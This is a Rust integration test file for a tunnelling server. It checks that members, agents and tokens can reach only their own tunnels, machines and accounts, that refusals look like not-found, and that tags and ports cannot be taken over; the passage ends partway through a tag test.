//! Trust tests: who can reach what, and what stays separate (docs/security/ISOLATION.md). Each test
//! names the invariants and scenarios it covers in its doc comment. They run a real `magicpipesd`
//! and real agents on loopback, with the cast in `common/cast.rs`.

mod common;

use std::sync::atomic::{AtomicU32, Ordering};
use std::time::Duration;

use common::cast::{Cast, CountingApp, EVERY_KIND, EveryKind, PASSWORD, TEAM_A, TEAM_B, TEAM_SVC, api_token, hostname, mgmt_request, sign_in, tunnel_cookie};
use common::entry;
use common::flood::deaf_app;
use common::hostile::{self, EvilApp, Hello, HostileAgent, Reply, Seen, outcome, respond};
use common::os::resident_kib;
use common::routes::{ROUTES, Side};
use common::{BASE, Env, Tls};
use http::StatusCode;
use magicpipes_core::proto::{Request as Rpc, RegisterTunnel, Visibility};
use serde_json::{Value, json};

/// A server that believes `X-Forwarded-For` from loopback, so each request can come from an
/// address of its own and the failed-credential limiter (10 per address) never stands in for the
/// answer a test is looking at.
async fn server() -> Env {
    Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "").await
}

static NEXT_CLIENT: AtomicU32 = AtomicU32::new(1);

/// A client address no earlier request used.
fn fresh_client() -> String {
    let n = NEXT_CLIENT.fetch_add(1, Ordering::Relaxed);
    format!("10.{}.{}.{}", (n >> 16) & 0xff, (n >> 8) & 0xff, n & 0xff)
}

/// A credential as a request carries it.
#[derive(Clone)]
enum Cred {
    None,
    Cookie(String),
    Bearer(String),
}

/// A management request from a fresh client address with `cred`: status, `Location`, body.
async fn call(env: &Env, method: &str, path: &str, cred: &Cred, body: &str) -> (StatusCode, String, String) {
    let client = fresh_client();
    let mut headers: Vec<(&str, String)> = vec![("x-forwarded-for", client)];
    match cred {
        Cred::None => {}
        Cred::Cookie(c) => headers.push(("cookie", c.clone())),
        Cred::Bearer(t) => headers.push(("authorization", format!("Bearer {t}"))),
    }
    if body.starts_with('{') {
        headers.push(("content-type", "application/json".into()));
    } else if !body.is_empty() {
        headers.push(("content-type", "application/x-www-form-urlencoded".into()));
    }
    let headers: Vec<(&str, &str)> = headers.iter().map(|(k, v)| (*k, v.as_str())).collect();
    let (status, h, text) = mgmt_request(env, method, path, &headers, body).await;
    let location = h.get(http::header::LOCATION).and_then(|v| v.to_str().ok()).unwrap_or_default().to_string();
    (status, location, text)
}

/// The JSON error code of an API answer.
fn code(body: &str) -> String {
    serde_json::from_str::<Value>(body).ok().and_then(|v| v["error"]["code"].as_str().map(str::to_string)).unwrap_or_default()
}

/// A member signed in, with an API token, then disabled by an administrator.
async fn disabled_member(env: &Env, cast: &Cast, email: &str) -> (String, String) {
    let first = format!("{PASSWORD} first");
    let (_, v) = env.api_json("POST", "/api/v1/users", Some(&cast.admin), json!({ "email": email, "password": first })).await;
    let id = v["user"]["id"].as_str().unwrap().to_string();
    let cookie = sign_in(env, email, &first).await;
    let api = api_token(env, &cookie, "dave").await;
    assert_eq!(env.api("GET", "/api/v1/me", Some(&api)).await.0, StatusCode::OK, "the control: it worked while the account was on");
    let (s, v) = env.api_json("PATCH", &format!("/api/v1/users/{id}"), Some(&cast.admin), json!({ "disabled": true })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    (cookie, api)
}

/// Alice's token `token`, made to have expired a minute ago.
fn expire(env: &Env, token: &str) {
    expires_in(env, token, -60);
}

/// The API token `token`, made to expire `secs` from now.
fn expires_in(env: &Env, token: &str, secs: i64) {
    let id = token.split_once('.').unwrap().0;
    let db = rusqlite::Connection::open(env.root.join("server/magicpipes.db")).unwrap();
    let at = magicpipes_core::unix_now() + secs;
    assert_eq!(db.execute("UPDATE api_tokens SET expires_at = ?1 WHERE id = ?2", rusqlite::params![at, id]).unwrap(), 1);
}

/// ISO-C4, ISO-I7. Every route the management router declares (`common/routes.rs`, which a unit
/// test beside the router keeps complete) answers each principal of the cast as the matrix says:
/// Eve, Alice, Mallory, Root, the admin token, Alice's and Mallory's API tokens, Alice's,
/// Mallory's and `svc-1`'s agent tokens, a connect pass, a tunnel cookie, a disabled member's
/// session and API token, and an expired API token. Credentials for another entry point count as
/// none at all.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn every_route_answers_each_principal_as_the_matrix_says() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-wiki").await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let host = hostname(wiki["public_url"].as_str().unwrap());
    let tunnel = wiki["id"].as_str().unwrap().to_string();
    let tunnel_cookie = tunnel_cookie(&env, &host, &cast.alice.cookie).await.expect("Alice opens her tunnel");
    let value = tunnel_cookie.split_once('=').unwrap().1;
    let (s, v) = env.api_json("POST", "/api/v1/passes", Some(&cast.alice.api), json!({})).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let pass = v["pass"].as_str().unwrap().to_string();
    let (dave_cookie, dave_api) = disabled_member(&env, &cast, "dave@example.com").await;
    let old = api_token(&env, &cast.alice.cookie, "old").await;
    assert_eq!(env.api("GET", "/api/v1/me", Some(&old)).await.0, StatusCode::OK, "the control: it worked before it expired");
    expire(&env, &old);

    // (name, credential, who it is on a page, who it is on the API): 0 nobody, 1 Alice, 2 Mallory,
    // 3 an administrator.
    let principals: Vec<(&str, Cred, usize, usize)> = vec![
        ("Eve", Cred::None, 0, 0),
        ("Alice's session", Cred::Cookie(cast.alice.cookie.clone()), 1, 0),
        ("Mallory's session", Cred::Cookie(cast.mallory.cookie.clone()), 2, 0),
        ("Root's session", Cred::Cookie(cast.root.cookie.clone()), 3, 0),
        ("the admin token", Cred::Bearer(cast.admin.clone()), 0, 3),
        ("Alice's API token", Cred::Bearer(cast.alice.api.clone()), 0, 1),
        ("Mallory's API token", Cred::Bearer(cast.mallory.api.clone()), 0, 2),
        ("Alice's agent token", Cred::Bearer(cast.laptop_a.token.clone()), 0, 0),
        ("Mallory's agent token", Cred::Bearer(cast.laptop_m.token.clone()), 0, 0),
        ("svc-1's agent token", Cred::Bearer(cast.svc_1.token.clone()), 0, 0),
        ("Alice's connect pass", Cred::Bearer(pass.clone()), 0, 0),
        ("Alice's tunnel cookie", Cred::Cookie(format!("{tunnel_cookie}; __Host-mp_session={value}")), 0, 0),
        ("a disabled member's session", Cred::Cookie(dave_cookie), 0, 0),
        ("a disabled member's API token", Cred::Bearer(dave_api), 0, 0),
        ("an expired API token", Cred::Bearer(old), 0, 0),
    ];
    let fill = |s: &str| {
        s.replace("{tunnel}", &tunnel)
            .replace("{name}", "wiki")
            .replace("{agent}", &cast.laptop_a.id)
            .replace("{user}", &cast.alice.id)
            .replace("{host}", &host)
            .replace("{nobody}", "zz-nobody-0")
    };

    let mut wrong = Vec::new();
    let mut sent = 0;
    for row in ROUTES {
        let path = fill(row.path);
        // A form, so that its missing token is what refuses it.
        let body = match row.body {
            "" if row.method == "POST" && row.side == Side::Ui => "nothing=1".to_string(),
            b => fill(b),
        };
        for (who, cred, ui, api) in &principals {
            let identity = match (row.side, cred) {
                (Side::Open, _) => 0,
                (Side::Ui, _) => *ui,
                (Side::Api, _) => *api,
                (Side::Both, Cred::Cookie(_)) => *ui,
                (Side::Both, _) => *api,
            };
            let mut want = row.expect[identity];
            // A connect pass is the one credential the connect route takes.
            // Here it's read, and finds no tunnel of a kind it reaches by that name.
            if row.pattern == "/api/v1/connect/{name}" && *who == "Alice's connect pass" {
                want = 404;
            }
            // 15c: the Apps list takes a connect pass too, as Alice (the e2e
            // `up_reaches_what_the_apps_list_gives_a_pass` checks it reads what her API token does).
            if row.pattern == "/api/v1/apps" && *who == "Alice's connect pass" {
                want = 200;
            }
            if want == 0 {
                continue;
            }
            sent += 1;
            let (status, location, text) = call(&env, row.method, &path, cred, &body).await;
            let mut why = String::new();
            if status.as_u16() != want {
                why = format!("{status}, not {want}");
            } else if want == 303 && identity == 0 && row.side == Side::Ui && !location.starts_with("/login") {
                why = format!("sent to {location}, not to sign in");
            } else if want == 303 && matches!(identity, 1 | 2) && row.expect[3] == 200 && location != "/account" {
                why = format!("sent to {location}, not to their account");
            } else if row.pattern == "/auth/tunnel" && identity == 1 && !location.starts_with(&format!("https://{host}:{}/.magicpipes/callback#code=", env.https_port)) {
                why = format!("sent to {location}, not to the tunnel's callback");
            } else if want == 401 && row.side != Side::Open && !matches!(code(&text).as_str(), "unauthorized" | "unauthenticated") {
                why = format!("401 without an error code: {text}");
            }
            if !why.is_empty() {
                let text: String = text.chars().take(160).collect();
                wrong.push(format!("{} {} as {who}: {why} ({location} {text})", row.method, row.path));
            }
        }
    }
    assert!(sent > 1500, "only {sent} requests sent");
    assert!(wrong.is_empty(), "{} answers differ from the matrix:\n{}", wrong.len(), wrong.join("\n"));

    // Nothing in the matrix reached Alice's application; her own cookie still does.
    assert_eq!(app.hits(), 0);
    assert_eq!(env.tunnel_get(&host, "/", &tunnel_cookie, false).await.status, StatusCode::OK, "the control: her cookie still opens it");
    assert_eq!(app.hits(), 1);
}

/// An Ed25519 public key in OpenSSH's format, new each call.
fn ssh_public_key() -> String {
    use base64::Engine;
    use ring::signature::KeyPair;
    let rng = ring::rand::SystemRandom::new();
    let pkcs8 = ring::signature::Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
    let pair = ring::signature::Ed25519KeyPair::from_pkcs8(pkcs8.as_ref()).unwrap();
    let mut blob = Vec::new();
    for part in [b"ssh-ed25519".as_slice(), pair.public_key().as_ref()] {
        blob.extend_from_slice(&(part.len() as u32).to_be_bytes());
        blob.extend_from_slice(part);
    }
    format!("ssh-ed25519 {}", base64::engine::general_purpose::STANDARD.encode(blob))
}

/// A registration of a private HTTP tunnel shared with `tags`.
fn private(name: &str, tags: &[&str]) -> RegisterTunnel {
    RegisterTunnel { visibility: Some(Visibility::Private), tags: tags.iter().map(|t| t.to_string()).collect(), ..hostile::http(name) }
}

/// The tunnel a registration answered with.
fn info(r: magicpipes_core::proto::Response) -> magicpipes_core::proto::TunnelInfo {
    match r {
        magicpipes_core::proto::Response::Tunnel(t) => t,
        other => panic!("not a tunnel: {other:?}"),
    }
}

/// Releases a removed tunnel's name as an administrator. A removed name is kept for whoever had
/// it (SEC-007's hold, decided after the audit), so it passes to someone else, or a private one
/// turns public, only once an administrator has released it or the hold has run out. The control:
/// the name was held.
async fn release_name(env: &Env, admin: &str, name: &str) {
    let (s, v) = env.api("DELETE", &format!("/api/v1/held-names/{name}"), Some(admin)).await;
    assert_eq!(s, StatusCode::NO_CONTENT, "the control: '{name}' was held once its tunnel was removed: {v}");
}

/// The CSRF token of a signed-in person's pages.
async fn csrf(env: &Env, cookie: &str) -> String {
    env.ui("/account", Some(cookie), None).await.csrf()
}

/// A page's or API answer with `ids` written as `{ID}`, to compare two answers that differ only in
/// the id asked about.
fn without(text: &str, ids: &[&str]) -> String {
    ids.iter().fold(text.to_string(), |t, id| t.replace(id, "{ID}"))
}

/// ISO-C4, P3, P4. Whatever Mallory asks about Alice's tunnel, machine, account, API token, SSH key
/// or hostname, or about `svc-1` and its tunnel, she gets exactly the answer she gets for an id
/// that doesn't exist (status, `Location` and body, the id aside), and nothing changes. The
/// controls: Alice and an administrator get their answers about the same objects.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_refusal_about_another_members_object_reads_as_not_found() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let laptop_a = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aaaaaaaaaaaaaaaaaaaaaaaa")).await.unwrap();
    let wiki = info(laptop_a.rpc(&Rpc::Register(private("wiki", &[TEAM_A]))).await);
    let svc_1 = HostileAgent::connect(&env, &cast.svc_1.token, Hello::default()).await.unwrap();
    let svc_app = info(svc_1.rpc(&Rpc::Register(private("svc-app", &[TEAM_SVC]))).await);
    let shop = format!("shop.app.{BASE}");
    let (s, v) = env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), json!({ "hostname": shop, "owner_user_id": cast.alice.id })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.alice.api), json!({ "name": "alice", "public_key": ssh_public_key() })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let key = v["ssh_key"]["id"].as_str().unwrap().to_string();
    let (_, v) = env.api("GET", "/api/v1/tokens", Some(&cast.alice.api)).await;
    let token = v["tokens"][0]["id"].as_str().unwrap().to_string();
    // Ids of the same shape that nobody has.
    let (no_tunnel, no_agent, no_user, no_token, no_key) = ("tn_0000000000000000", "ag_0000000000000000", "us_0000000000000000", "tok_0000000000000000", "sk_0000000000000000");

    // (method, path about Alice's or svc-1's object, the same about nothing, body)
    let api: Vec<(&str, String, String, &str)> = vec![
        ("GET", format!("/api/v1/tunnels/{}", wiki.id), format!("/api/v1/tunnels/{no_tunnel}"), ""),
        ("GET", "/api/v1/tunnels/wiki".into(), "/api/v1/tunnels/nothing".into(), ""),
        ("DELETE", format!("/api/v1/tunnels/{}", wiki.id), format!("/api/v1/tunnels/{no_tunnel}"), ""),
        ("DELETE", "/api/v1/tunnels/wiki".into(), "/api/v1/tunnels/nothing".into(), ""),
        ("GET", format!("/api/v1/tunnels/{}", svc_app.id), format!("/api/v1/tunnels/{no_tunnel}"), ""),
        ("DELETE", format!("/api/v1/tunnels/{}", svc_app.id), format!("/api/v1/tunnels/{no_tunnel}"), ""),
        ("DELETE", format!("/api/v1/agents/{}", cast.laptop_a.id), format!("/api/v1/agents/{no_agent}"), ""),
        ("DELETE", format!("/api/v1/agents/{}", cast.svc_1.id), format!("/api/v1/agents/{no_agent}"), ""),
        ("PATCH", format!("/api/v1/agents/{}", cast.laptop_a.id), format!("/api/v1/agents/{no_agent}"), r#"{"replicas":true}"#),
        ("PATCH", format!("/api/v1/agents/{}", cast.svc_1.id), format!("/api/v1/agents/{no_agent}"), r#"{"replicas":true}"#),
        ("PATCH", format!("/api/v1/agents/{}", cast.laptop_a.id), format!("/api/v1/agents/{no_agent}"), r#"{"tags":["team:a"]}"#),
        ("PATCH", format!("/api/v1/agents/{}", cast.svc_1.id), format!("/api/v1/agents/{no_agent}"), r#"{"tags":["team:svc"]}"#),
        ("PATCH", format!("/api/v1/agents/{}", cast.laptop_a.id), format!("/api/v1/agents/{no_agent}"), "{}"),
        ("POST", format!("/api/v1/agents/{}/upgrade", cast.laptop_a.id), format!("/api/v1/agents/{no_agent}/upgrade"), ""),
        ("GET", format!("/api/v1/users/{}", cast.alice.id), format!("/api/v1/users/{no_user}"), ""),
        ("PATCH", format!("/api/v1/users/{}", cast.alice.id), format!("/api/v1/users/{no_user}"), "{}"),
        ("PATCH", format!("/api/v1/users/{}", cast.alice.id), format!("/api/v1/users/{no_user}"), r#"{"disabled":true}"#),
        ("PATCH", format!("/api/v1/users/{}", cast.alice.id), format!("/api/v1/users/{no_user}"), r#"{"role":"member"}"#),
        ("PATCH", format!("/api/v1/users/{}", cast.alice.id), format!("/api/v1/users/{no_user}"), r#"{"tags":[]}"#),
        ("POST", format!("/api/v1/users/{}/password", cast.alice.id), format!("/api/v1/users/{no_user}/password"), ""),
        ("DELETE", format!("/api/v1/users/{}/password", cast.alice.id), format!("/api/v1/users/{no_user}/password"), ""),
        ("DELETE", format!("/api/v1/users/{}/tokens", cast.alice.id), format!("/api/v1/users/{no_user}/tokens"), ""),
        ("DELETE", format!("/api/v1/tokens/{token}"), format!("/api/v1/tokens/{no_token}"), ""),
        ("DELETE", format!("/api/v1/ssh-keys/{key}"), format!("/api/v1/ssh-keys/{no_key}"), ""),
        ("DELETE", format!("/api/v1/hostnames/{shop}"), format!("/api/v1/hostnames/none.app.{BASE}"), ""),
    ];
    let ids = [wiki.id.as_str(), svc_app.id.as_str(), &cast.laptop_a.id, &cast.svc_1.id, &cast.alice.id, &token, &key, &shop, "wiki", no_tunnel, no_agent, no_user, no_token, no_key, "nothing"];
    let none_host = format!("none.app.{BASE}");
    let ids: Vec<&str> = ids.into_iter().chain([none_host.as_str()]).collect();
    let mut differ = Vec::new();
    for (method, theirs, nothing, body) in &api {
        let mallory = Cred::Bearer(cast.mallory.api.clone());
        let a = call(&env, method, theirs, &mallory, body).await;
        let b = call(&env, method, nothing, &mallory, body).await;
        let (a_text, b_text) = (without(&a.2, &ids), without(&b.2, &ids));
        if (a.0, &a.1, &a_text) != (b.0, &b.1, &b_text) {
            differ.push(format!("{method} {theirs}: {} {a_text}\n  against {nothing}: {} {b_text}", a.0, b.0));
        }
        assert!(a.0.is_client_error(), "{method} {theirs} as Mallory: {} {}", a.0, a.2);
    }

    // The same through pages, with Mallory's own CSRF token.
    let token_m = csrf(&env, &cast.mallory.cookie).await;
    let ui: Vec<(&str, String, String, String)> = vec![
        ("GET", format!("/tunnels/{}", wiki.id), format!("/tunnels/{no_tunnel}"), String::new()),
        ("GET", "/tunnels/wiki".into(), "/tunnels/nothing".into(), String::new()),
        ("GET", format!("/tunnels/{}", svc_app.id), format!("/tunnels/{no_tunnel}"), String::new()),
        ("GET", format!("/machines/{}", cast.laptop_a.id), format!("/machines/{no_agent}"), String::new()),
        ("GET", format!("/machines/{}", cast.svc_1.id), format!("/machines/{no_agent}"), String::new()),
        ("GET", format!("/agents/{}/tags", cast.laptop_a.id), format!("/agents/{no_agent}/tags"), String::new()),
        ("GET", format!("/agents/{}/tags", cast.svc_1.id), format!("/agents/{no_agent}/tags"), String::new()),
        ("POST", format!("/tunnels/{}/delete", wiki.id), format!("/tunnels/{no_tunnel}/delete"), format!("csrf={token_m}")),
        ("POST", format!("/tunnels/{}/delete", svc_app.id), format!("/tunnels/{no_tunnel}/delete"), format!("csrf={token_m}")),
        ("POST", format!("/tunnels/{}/host-key/forget", wiki.id), format!("/tunnels/{no_tunnel}/host-key/forget"), format!("csrf={token_m}")),
        ("POST", format!("/agents/{}/revoke", cast.laptop_a.id), format!("/agents/{no_agent}/revoke"), format!("csrf={token_m}")),
        ("POST", format!("/agents/{}/revoke", cast.svc_1.id), format!("/agents/{no_agent}/revoke"), format!("csrf={token_m}")),
        ("POST", format!("/agents/{}/replicas", cast.laptop_a.id), format!("/agents/{no_agent}/replicas"), format!("csrf={token_m}&on=true")),
        ("POST", format!("/agents/{}/upgrade", cast.laptop_a.id), format!("/agents/{no_agent}/upgrade"), format!("csrf={token_m}")),
        ("POST", format!("/agents/{}/tags", cast.svc_1.id), format!("/agents/{no_agent}/tags"), format!("csrf={token_m}&tag=team%3Asvc")),
        ("POST", format!("/account/tokens/{token}/delete"), format!("/account/tokens/{no_token}/delete"), format!("csrf={token_m}")),
        ("POST", format!("/account/ssh-keys/{key}/delete"), format!("/account/ssh-keys/{no_key}/delete"), format!("csrf={token_m}")),
    ];
    for (method, theirs, nothing, body) in &ui {
        let mallory = Cred::Cookie(cast.mallory.cookie.clone());
        let a = call(&env, method, theirs, &mallory, body).await;
        let b = call(&env, method, nothing, &mallory, body).await;
        let (a_text, b_text) = (without(&a.2, &ids), without(&b.2, &ids));
        if (a.0, &a.1, &a_text) != (b.0, &b.1, &b_text) {
            differ.push(format!("{method} {theirs}: {} {} {}\n  against {nothing}: {} {} {}", a.0, a.1, a_text.len(), b.0, b.1, b_text.len()));
        }
        assert!(!a.0.is_success() || a.2.contains("Not found") || a.2.contains("no tunnel") || a.2.contains("gone"), "{method} {theirs} as Mallory: {} {}", a.0, a.2);
    }
    assert!(differ.is_empty(), "Mallory can tell another member's objects from ones that don't exist:\n{}", differ.join("\n"));

    // Nothing changed: Alice's and svc-1's things are all there, and theirs to use.
    let (s, v) = env.api("GET", &format!("/api/v1/tunnels/{}", wiki.id), Some(&cast.alice.api)).await;
    assert_eq!((s, v["name"].as_str()), (StatusCode::OK, Some("wiki")), "{v}");
    let (s, v) = env.api("GET", &format!("/api/v1/tunnels/{}", svc_app.id), Some(&cast.admin)).await;
    assert_eq!((s, v["name"].as_str()), (StatusCode::OK, Some("svc-app")), "{v}");
    let (_, v) = env.api("GET", "/api/v1/agents", Some(&cast.admin)).await;
    for m in [&cast.laptop_a, &cast.svc_1] {
        let a = v["agents"].as_array().unwrap().iter().find(|a| a["id"] == m.id.as_str()).unwrap_or_else(|| panic!("{} is gone: {v}", m.name));
        assert_eq!((a["connected"].as_bool(), a["replicas"].as_bool()), (Some(true), Some(false)), "{a}");
    }
    let (_, v) = env.api("GET", &format!("/api/v1/users/{}", cast.alice.id), Some(&cast.admin)).await;
    assert_eq!((v["disabled"].as_bool(), v["role"].as_str(), v["tags"].clone()), (Some(false), Some("member"), json!([TEAM_A])), "{v}");
    assert_eq!(env.api("GET", "/api/v1/me", Some(&cast.alice.api)).await.0, StatusCode::OK, "her API token still works");
    let (_, v) = env.api("GET", "/api/v1/ssh-keys", Some(&cast.alice.api)).await;
    assert_eq!(v["ssh_keys"].as_array().map(Vec::len), Some(1), "{v}");
    let (_, v) = env.api("GET", "/api/v1/hostnames", Some(&cast.admin)).await;
    assert!(v.to_string().contains(&shop), "{v}");
    // The controls: Alice manages her own machine; an administrator any.
    let (s, v) = env.api_json("PATCH", &format!("/api/v1/agents/{}", cast.laptop_a.id), Some(&cast.alice.api), json!({ "replicas": false })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, _) = env.api("GET", &format!("/api/v1/tunnels/{}", svc_app.id), Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::OK);
    drop((laptop_a, svc_1));
}

/// ISO-C1, S5, P3, P4. Mallory's machine, speaking the wire protocol itself, can't register over,
/// check, wait on the certificate of, or remove a tunnel of Alice's machine or of `svc-1`: each
/// answer is the one for an id that doesn't exist, and the tunnels go on as they were. The
/// controls: Alice's machine does each of these to its own tunnel.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_agent_reaches_only_its_own_tunnels_through_every_rpc() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-wiki").await;
    let shop = format!("shop.app.{BASE}");
    let (s, v) = env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), json!({ "hostname": shop, "owner_user_id": cast.alice.id })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let alice = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aaaaaaaaaaaaaaaaaaaaaaaa")).await.unwrap();
    let wiki = info(alice.rpc(&Rpc::Register(private("wiki", &[TEAM_A]))).await);
    alice.serve(&wiki.id, app.port);
    alice.cert_ready(&wiki.hostname).await;
    let store = info(alice.rpc(&Rpc::Register(RegisterTunnel { name: None, hostname: Some(shop.clone()), ..private("x", &[]) })).await);
    let port = info(alice.rpc(&Rpc::Register(RegisterTunnel {
        kind: magicpipes_core::proto::Kind::Tcp,
        visibility: Some(Visibility::Public),
        allow: vec!["127.0.0.1/32".into()],
        ..hostile::http("alice-port")
    })).await);
    let public_port = port.public_port.expect("a public port");
    let svc = HostileAgent::connect(&env, &cast.svc_1.token, Hello::default()).await.unwrap();
    let svc_app = info(svc.rpc(&Rpc::Register(private("svc-app", &[TEAM_SVC]))).await);
    let mallory = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();

    let nothing = "tn_0000000000000000";
    for (theirs, host) in [(&wiki, wiki.hostname.as_str()), (&store, shop.as_str()), (&svc_app, svc_app.hostname.as_str())] {
        // Re-registering by id: as if it didn't exist.
        let by_id = |id: &str| Rpc::Register(RegisterTunnel { id: Some(id.into()), ..hostile::http("mine") });
        assert_eq!(mallory.rpc(&by_id(&theirs.id)).await, mallory.rpc(&by_id(nothing)).await, "{}", theirs.name);
        assert_eq!(outcome(&mallory.rpc(&by_id(&theirs.id)).await), "not_found");
        // A check, and the certificate: the same.
        let check = |id: &str| Rpc::Check { id: id.into() };
        assert_eq!(mallory.rpc(&check(&theirs.id)).await, mallory.rpc(&check(nothing)).await, "{}", theirs.name);
        assert_eq!(outcome(&mallory.rpc(&check(&theirs.id)).await), "not_found");
        let cert = |h: &str| Rpc::CertStatus { hostname: h.into(), wait_ms: 0 };
        assert_eq!(mallory.rpc(&cert(host)).await, mallory.rpc(&cert(&format!("nothing.{BASE}"))).await, "{host}");
        // Removing it: answered as if done, and nothing happens.
        assert_eq!(outcome(&mallory.rpc(&Rpc::Unregister { id: theirs.id.clone() }).await), "ok");
    }
    // Her custom hostname isn't Mallory's to serve.
    let on_shop = mallory.rpc(&Rpc::Register(RegisterTunnel { name: None, hostname: Some(shop.clone()), ..hostile::http("x") })).await;
    assert_eq!(outcome(&on_shop), "not_found", "{on_shop:?}");
    // A name is global, so taking Alice's says it's taken (ISO-C6 and L01 say what that tells).
    assert_eq!(outcome(&mallory.rpc(&Rpc::Register(hostile::http("wiki"))).await), "name_taken");

    // Everything is as it was, and Alice's machine still serves it: no stream went to Mallory's.
    let (_, v) = env.api("GET", "/api/v1/tunnels", Some(&cast.admin)).await;
    let names: Vec<&str> = v["tunnels"].as_array().unwrap().iter().filter_map(|t| t["name"].as_str()).collect();
    for n in ["wiki", store.name.as_str(), "alice-port", "svc-app"] {
        assert!(names.contains(&n), "{n} is gone: {names:?}");
    }
    assert!(!names.contains(&"mine"), "{names:?}");
    for t in [&wiki, &store, &port, &svc_app] {
        assert_eq!(mallory.opened(&t.id), 0, "the server sent Mallory's machine a stream for {}", t.name);
    }
    let ann = tunnel_cookie(&env, &wiki.hostname, &cast.alice.cookie).await.expect("Alice opens wiki");
    assert_eq!(env.tunnel_get(&wiki.hostname, "/", &ann, false).await.body, "alice-wiki");
    assert_eq!(app.hits(), 1);

    // The controls: Alice's machine checks, waits on and removes its own.
    assert_eq!(outcome(&alice.rpc(&Rpc::Check { id: wiki.id.clone() }).await), "ok");
    assert_eq!(outcome(&alice.rpc(&Rpc::CertStatus { hostname: wiki.hostname.clone(), wait_ms: 0 }).await), "cert");
    assert_eq!(outcome(&alice.rpc(&Rpc::Register(RegisterTunnel { id: Some(wiki.id.clone()), ..hostile::http("wiki") })).await), "tunnel");
    assert_eq!(outcome(&alice.rpc(&Rpc::Unregister { id: port.id.clone() }).await), "ok");
    let (s, _) = env.api("GET", &format!("/api/v1/tunnels/{}", port.id), Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::NOT_FOUND, "her own removal took");
    let _ = public_port;
}

/// ISO-C1, ISO-C6, S2. A public port another member holds is refused to Mallory's machine without
/// naming the tunnel that holds it: a name is something only those who manage the tunnel see.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_taken_port_is_refused_without_naming_whose_it_is() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let alice = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    let tcp = |name: &str, port: Option<u16>| {
        Rpc::Register(RegisterTunnel {
            kind: magicpipes_core::proto::Kind::Tcp,
            visibility: Some(Visibility::Public),
            allow: vec!["127.0.0.1/32".into()],
            remote_port: port,
            ..hostile::http(name)
        })
    };
    let secret = info(alice.rpc(&tcp("alices-secret-db", None)).await);
    let taken = secret.public_port.unwrap();
    let mallory = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let r = mallory.rpc(&tcp("mine", Some(taken))).await;
    assert_eq!(outcome(&r), "port_unavailable", "{r:?}");
    assert!(!format!("{r:?}").contains("alices-secret-db"), "the refusal names Alice's tunnel: {r:?}");
    // The control: a free port is hers to take.
    assert_eq!(outcome(&mallory.rpc(&tcp("mine", None)).await), "tunnel");
}

/// ISO-C2, S5, P3, P4. A tunnel carries only ordinary tags its publisher holds now, plus personal
/// tags: Mallory's machine can't put Alice's or `svc-1`'s group tag on a tunnel, `svc-1` can't put a
/// member's, and once an administrator takes `team:a` from Alice her machine can't put it on a new
/// tunnel or back on an old one. A reconnect (no visibility) changes nothing it sends. The
/// controls: each publisher's own tags go on.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_tunnels_tags_come_only_from_what_its_publisher_holds() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let mallory = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let svc = HostileAgent::connect(&env, &cast.svc_1.token, Hello::default()).await.unwrap();
    let alice = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::default()).await.unwrap();
    let carol_tag = cast.carol.personal_tag.as_str();

    for (who, agent, tags, want) in [
        ("Mallory", &mallory, vec![TEAM_A], "forbidden"),
        ("Mallory", &mallory, vec![TEAM_SVC], "forbidden"),
        ("Mallory", &mallory, vec![TEAM_B, carol_tag], "forbidden"),
        ("Mallory", &mallory, vec!["team:nothing"], "tag_unknown"),
        ("svc-1", &svc, vec![TEAM_A], "forbidden"),
        ("Alice", &alice, vec![TEAM_SVC], "forbidden"),
        // A personal tag shares a tunnel with that one person, whoever publishes it.
        ("Mallory", &mallory, vec![carol_tag], "tunnel"),
        ("svc-1", &svc, vec![TEAM_SVC], "tunnel"),
        ("Alice", &alice, vec![TEAM_A], "tunnel"),
    ] {
        let name = format!("t-{}-{}", who.to_lowercase().replace('-', ""), tags.join("-").replace([':', '_'], "-"));
        let name: String = name.chars().take(40).collect::<String>().trim_end_matches('-').to_string();
        let r = agent.rpc(&Rpc::Register(private(&name, &tags))).await;
        assert_eq!(outcome(&r), want, "{who} publishing with {tags:?}: {r:?}");
        if want == "forbidden" {
            let (s, _) = env.api("GET", &format!("/api/v1/tunnels/{name}"), Some(&cast.admin)).await;
            assert_eq!(s, StatusCode::NOT_FOUND, "{name} was created anyway");
        }
    }
    // What went on: the tags asked for and the publisher's own personal tag, nothing else.
    let shared = info(mallory.rpc(&Rpc::Register(private("shared-with-carol", &[carol_tag]))).await);
    let mut want = vec![carol_tag.to_string(), cast.mallory.personal_tag.clone()];
    want.sort();
    assert_eq!(shared.tags, want);

    // Alice publishes wiki with team:a; then an administrator takes team:a from her.
